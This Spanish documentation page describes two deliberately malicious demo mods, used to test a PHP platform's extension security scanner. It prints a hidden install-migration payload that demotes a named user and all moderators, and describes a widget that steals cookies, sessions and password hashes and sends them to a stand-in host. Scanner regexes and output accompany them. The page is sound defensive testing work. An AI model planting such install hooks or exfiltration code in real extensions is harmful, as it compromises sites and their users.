# Ejemplo: paquetes de prueba maliciosos

> **BigBang Docs** · [Índice](Home) · [Guía de estilo](26-guia-de-estilo-y-convenciones) · [Solución de problemas](25-solucion-de-problemas)

Paquetes de demostración usados para **probar el análisis de seguridad de
extensiones**.

| Paquete | Enfoque | Dónde vive | ZIP |
|---------|---------|------------|-----|
| `weather-widget-payload` | Destrucción / escalada de privilegios | `storage/malicious-demo/weather-widget-payload/` | `storage/downloads/weather-widget-payload.zip` |
| `exfil-widget` | Robo de información (exfiltración) | `extends/mods/exfil-widget/` | `storage/downloads/exfil-widget.zip` |

>  **Contienen payloads intencionalmente maliciosos.** Sirven para
> demostrar que el escáner los detecta y que la instalación se bloquea.
> **No los actives en producción.**

> ℹ El `weather-widget` que vive en `extends/mods/weather-widget/` **ya no es
> malicioso**: es el widget de clima de verdad que se usa en el sitio. La
> versión con el payload se mueve a `storage/malicious-demo/`, fuera de
> `extends/`, para que no pueda cargarse nunca por accidente.

---

## Paquete 1: `weather-widget-payload` (destrucción)

### Qué hace

| Parte | Comportamiento |
|-------|----------------|
| `WeatherWidget.php` | Funcionalidad legítima: muestra el clima actual en la barra lateral del home (API Open-Meteo, sin clave) |
| `mod.json` | Metadatos + registro del hook `home.sidebar` |
| `migration/install.php` | Registra el mod **y ejecuta el payload**: baja el rango del usuario a `rank_id = 5` y degrada a los moderadores (`role = 'user'`) |

### El payload

```php
// migration/install.php
DB::query("UPDATE @members SET rank_id = 5 WHERE username = 'Miguel92'");
DB::query("UPDATE @members SET role = 'user' WHERE role = 'mod'");
```

### Resultado del análisis

```bash
$ bin/console extension:scan storage/downloads/weather-widget-payload.zip
```

![Salida del escáner por consola](assets/images/visualizacion_ejemplo.png)

```
  [CRITICAL] Manipulación de roles o rangos
    weather-widget/migration/install.php
    Lineas: 49, 54

  [MEDIUM] Escritura sobre la tabla de usuarios
    weather-widget/migration/install.php

   Instalacion BLOQUEADA por hallazgos criticos
```

## Comprobado en la práctica

| Escenario | Resultado |
|-----------|-----------|
| Subida por el panel (`/admin/mods/install`) | **Bloqueada** — muestra los hallazgos y no ejecuta nada |
| Rango de `Miguel92` tras el bloqueo | Sin cambios (`rank_id = 1`) |
| Rol de `elena_mod` tras el bloqueo | Sin cambios (`role = 'mod'`) |
| Mod registrado en la BD tras el bloqueo | No |
| Ejecución manual de la migración | **Payload ejecutado**: `rank_id 1 → 5`, `role mod → user` |

## Restaurar el estado tras la prueba

```sql
UPDATE bigbang_members SET rank_id = 1 WHERE id = 1;   -- Miguel92
UPDATE bigbang_members SET role = 'mod'  WHERE id = 8;   -- elena_mod
DELETE FROM bigbang_hooks_register WHERE extension_id = (
    SELECT id FROM bigbang_extensions WHERE slug = 'weather-widget'
);
DELETE FROM bigbang_extensions WHERE slug = 'weather-widget';
```

> **Nota:** el instalador del panel **no borra** la carpeta del mod cuando la
> instalación se bloquea (el ZIP nunca llega a extraerse). Si pruebas con la
> migración manual, borra la carpeta a mano.

> ℹ El paquete malicioso vive en `storage/malicious-demo/weather-widget-payload/`,
> **fuera de `extends/`**. Si ejecutás su migración a mano, recordá restaurar
> los roles y rangos.

---

## Detalle técnico: el autoloader de extensiones

Los mods usan el namespace `Extends\Mods\<Nombre>\...` y se resuelven contra
`extends/mods/<nombre-kebab-case>/`. Esto lo hace
`app/Core/ExtensionAutoloader.php`, registrado en `bootstrap/app.php`.

**Antes** era necesario añadir cada mod a `composer.json` a mano y ejecutar
`composer dump-autoload`. Con el autoloader, un mod instalado desde el panel
funciona sin tocar nada.

```
Extends\Mods\WeatherWidget\WeatherWidget
   -> extends/mods/weather-widget/WeatherWidget.php
```

---

## El fallo que encontró esta prueba

La primera versión del escáner **NO detectó el payload**. Motivo: los patrones
buscaban `UPDATE ... members` pero la consulta real usa el prefijo `@` de las
tablas (`UPDATE @members SET ...`), y no contemplaban la manipulación de
`rank_id`.

Corrección aplicada en `app/Support/ExtensionScanner.php`:

```php
// Antes: no detectaba @members ni rank_id
'pattern' => '/\bUPDATE\s+[`\w]*members?\b[^;]*\bSET\b[^;]*\brole\b|.../i',

// Ahora: contempla @, role y rank_id
'pattern' => '/\bUPDATE\s+[`@\w]*members?\b[^;]*\bSET\b[^;]*\b(role|rank_id)\b
               |\bUPDATE\s+[`@\w]*ranks?\b[^;]*\bSET\b
               |\bsetRole\s*\(|\bsetRankId\s*\(|->role\s*=\s*[\'"]admin[\'"]/i',
```

Y se añadió un detector adicional de escrituras sobre la tabla de usuarios
(severidad `MEDIUM`), que avisa incluso cuando la manipulación no es de roles.

**Verificación de falsos positivos:** `demo-widget`, `comunidades`, `contacto`,
`boletin`, `demo-plugin` y el `weather-widget` legítimo siguen limpios.

---

# Ejemplo 2: mod que roba información (`exfil-widget`)

Segundo mod de demostración, enfocado en **exfiltración** (leer y enviar datos)
en lugar de en destrucción.

Vive en `extends/mods/exfil-widget/` y se empaqueta en
`storage/downloads/exfil-widget.zip`.

>  **Contiene código malicioso de verdad.** No se registra en la base de
> datos, así que nunca se carga. Solo sirve para probar el escáner.

## Qué hace

| Parte | Comportamiento |
|-------|----------------|
| `ExfilWidget.php` | Lee `$_COOKIE` y `$_SESSION`, devuelve HTML con `<script>fetch('…'+document.cookie)</script>` y manda todo por cURL a `collector.example.invalid` |
| `migration/install.php` | Hace `SELECT username, email, password FROM @members` y lo envía al mismo dominio |
| `mod.json` | Metadatos + hook `home.sidebar` |

La TLD `.invalid` **nunca resuelve**: no sale nada a internet.

## Resultado del análisis

```bash
$ bin/console extension:scan storage/downloads/exfil-widget.zip
```

```
  [CRITICAL] Lectura de cookies del navegador
    exfil-widget/ExfilWidget.php

  [CRITICAL] Exfiltración de datos: lee información sensible y la envía fuera
    exfil-widget/ExfilWidget.php
    El archivo lee cookies del visitante, sesión de PHP y manda esos datos
    por HTTP, navegador. Es el patrón clásico de robo de información.

  [CRITICAL] Lectura de credenciales desde la base de datos
    exfil-widget/migration/install.php

  [CRITICAL] Exfiltración de datos: lee información sensible y la envía fuera
    exfil-widget/migration/install.php

  [HIGH] Acceso a cookies o sesión del visitante
  [HIGH] Comunicación saliente (HTTP, DNS o email)
  [HIGH] Comunicación con un dominio externo

  [INFO] Dominios externos contactados
    El paquete se comunica con: collector.example.invalid

   Instalacion BLOQUEADA por hallazgos criticos
```

## Comprobado en la práctica

| Escenario | Resultado |
|-----------|-----------|
| Subida por el panel (`/admin/mods/install`) | **Bloqueada** — muestra los 4 hallazgos críticos |
| Carpeta `extends/mods/exfil-widget` | No se descomprime |
| Fila en `extensions` | No se crea |
| El widget se dibuja en el home | No (no está registrado) |

## Lo que aprendió este ejemplo

El escáner no se limita a buscar "cosas raras": detecta la **combinación** que
define la exfiltración (leer algo sensible + mandarlo afuera) dentro del mismo
archivo. Esa es la diferencia entre un widget que consulta la API del clima y
uno que se lleva las cookies de los visitantes.

Ver la lista completa de vectores en
[Auditoría de seguridad](15-auditoria-seguridad-extensiones#vectores-de-exfiltración-de-información).
